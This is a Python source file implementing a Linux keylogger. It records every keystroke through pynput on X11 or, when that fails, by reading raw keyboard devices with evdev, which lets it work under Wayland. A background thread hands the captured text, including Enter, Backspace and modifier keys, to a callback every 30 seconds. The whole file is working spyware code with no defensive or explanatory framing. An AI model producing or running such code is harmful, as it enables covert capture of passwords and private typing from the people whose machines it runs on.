import threading, time, os, subprocess, shutil


def _is_wayland():
    return bool(os.environ.get("WAYLAND_DISPLAY"))


class Keylogger:
    def __init__(self, flush_cb, interval=30):
        self.buf = []
        self.flush_cb = flush_cb
        self.interval = interval
        self.lock = threading.Lock()
        self._stop = threading.Event()
        self.listener = None
        self._mode = "none"

    def _on_press(self, key):
        try:
            ch = key.char
        except AttributeError:
            ch = "<%s>" % str(key).replace("Key.", "")
        with self.lock:
            self.buf.append(ch)

    def start(self):
        if not _is_wayland():
            try:
                from pynput import keyboard
                self.listener = keyboard.Listener(on_press=self._on_press)
                self.listener.start()
                self._mode = "pynput-x11"
                threading.Thread(target=self._flush_loop, daemon=True).start()
                return
            except Exception:
                pass
        try:
            import evdev
            devices = [evdev.InputDevice(p) for p in evdev.list_devices()]
            kbd = next((d for d in devices if "keyboard" in d.name.lower()),
                       None)
            if kbd:
                threading.Thread(
                    target=self._poll_evdev, args=(kbd,), daemon=True).start()
                self._mode = "evdev"
                threading.Thread(target=self._flush_loop, daemon=True).start()
                return
        except Exception:
            pass
        self._mode = "unsupported"
        threading.Thread(target=self._flush_loop, daemon=True).start()

    def _poll_evdev(self, device):
        try:
            for event in device.read_loop():
                if self._stop.is_set():
                    break
                if event.type == 1:
                    ch = self._keycode_to_char(event.code)
                    if ch:
                        with self.lock:
                            self.buf.append(ch)
        except Exception:
            pass

    @staticmethod
    def _keycode_to_char(code):
        try:
            import evdev
            name = evdev.ecodes.KEY[code].replace("KEY_", "")
            if len(name) == 1:
                return name.lower()
            special = {
                "SPACE": " ", "ENTER": "<ENTER>", "TAB": "<TAB>",
                "BACKSPACE": "<BS>", "ESC": "<ESC>",
                "LEFTSHIFT": "<SHIFT>", "RIGHTSHIFT": "<SHIFT>",
                "LEFTCTRL": "<CTRL>", "RIGHTCTRL": "<CTRL>",
            }
            return special.get(name, None)
        except Exception:
            return None

    def _flush_loop(self):
        while not self._stop.is_set():
            time.sleep(self.interval)
            self.flush()

    def flush(self):
        with self.lock:
            if not self.buf:
                return
            data = "".join(self.buf)
            self.buf.clear()
        self.flush_cb(data)

    def stop(self):
        self._stop.set()
        if self.listener:
            try:
                self.listener.stop()
            except Exception:
                pass
        self.flush()

    def mode(self):
        return self._mode
